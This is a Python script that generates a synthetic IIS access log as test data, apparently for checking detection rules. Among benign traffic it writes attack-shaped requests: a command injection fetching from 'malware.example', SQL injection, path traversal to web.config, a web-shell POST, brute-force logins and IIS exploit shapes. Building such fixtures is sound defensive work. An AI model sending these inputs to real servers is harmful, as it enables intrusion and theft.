"""Write samples/sample.log. Every name, address and request is made up.

The addresses are from ranges reserved for documentation. The attack lines copy
the published shape that detection rules look for and are not working exploits.
"""

import random
from datetime import datetime, timedelta
from pathlib import Path

FIELDS = ("date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip "
          "cs(User-Agent) cs(Referer) cs-host sc-status sc-substatus sc-win32-status time-taken "
          "X-Forwarded-For")
CHROME = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+Chrome/143.0.0.0+Safari/537.36"
USERS = ["CONTOSO\\asmith", "CONTOSO\\bjones", "CONTOSO\\cpatel"]
PAGES = ["/", "/default.aspx", "/reports/monthly.aspx", "/css/site.css", "/images/logo.png"]


def build() -> str:
    rng = random.Random(7)
    start = datetime(2026, 12, 16, 8, 0, 0)
    rows = []

    def add(seconds, ip, path, query="-", status="200 0 0", method="GET", agent=CHROME,
            user="-", referrer="-", forwarded="-"):
        when = start + timedelta(seconds=seconds)
        rows.append((when, f"{when:%Y-%m-%d %H:%M:%S} 10.0.0.5 {method} {path} {query} 443 {user} "
                           f"{ip} {agent} {referrer} portal.contoso.example {status} "
                           f"{rng.randint(1, 400)} {forwarded}"))

    for _ in range(300):
        add(rng.randint(0, 14000), f"192.0.2.{rng.randint(10, 40)}", rng.choice(PAGES),
            user=rng.choice(USERS))
    add(500, "192.0.2.15", "/account/reset.aspx", "email=a.smith%40contoso.example&token=abc123")

    # NemesIIS shape: quote, comma, bracket, line separator and a multi-dot path.
    shape = "/app/%E2%80%9C,x)%E2%80%A8PLACEHOLDER/.../default.aspx"
    add(3600, "203.0.113.50", shape, status="404 0 0", agent="python-requests/2.32")
    add(3605, "203.0.113.50", shape, status="500 0 0", agent="python-requests/2.32")
    add(3700, "203.0.113.50", "/(X(A))/..%2fWebResource.axd", status="500 0 0",
        agent="python-requests/2.32")
    add(3900, "203.0.113.50", "/uploads/sh.aspx", method="POST", agent="python-requests/2.32")

    # iis2bleed shape: a 404 on a short name, then a 206 with Windows error 998.
    add(5000, "198.51.100.23", "/WEB~1.CON", status="404 0 0", agent="curl/8.9")
    add(5004, "198.51.100.23", "/images/logo.png", status="206 0 998", agent="curl/8.9")

    # Everyday internet noise.
    add(6000, "198.51.100.77", "/item.aspx", "id=1+union+select+1,2", agent="sqlmap/1.9")
    add(6010, "198.51.100.77", "/.env", status="404 0 2", agent="sqlmap/1.9")
    add(6100, "198.51.100.80", "/fetch.aspx",
        "u=;curl+http://malware.example/a.exe", status="403 0 0", agent="=1+1")
    for attempt in range(25):
        add(7000 + attempt * 4, "203.0.113.99", "/ews/exchange.asmx", status="401 1 1326")
    add(8000, "10.0.0.9", "/login.aspx", "q=../../web.config", status="403 0 0",
        forwarded="203.0.113.7")

    rows.sort(key=lambda row: row[0])
    head = ["#Software: Microsoft Internet Information Services 10.0", "#Version: 1.0",
            f"#Date: {start:%Y-%m-%d %H:%M:%S}", f"#Fields: {FIELDS}"]
    return "\r\n".join(head + [line for _, line in rows]) + "\r\n"


if __name__ == "__main__":
    target = Path(__file__).with_name("sample.log")
    target.write_bytes(build().encode("utf-8"))
    print(f"Wrote {target}")
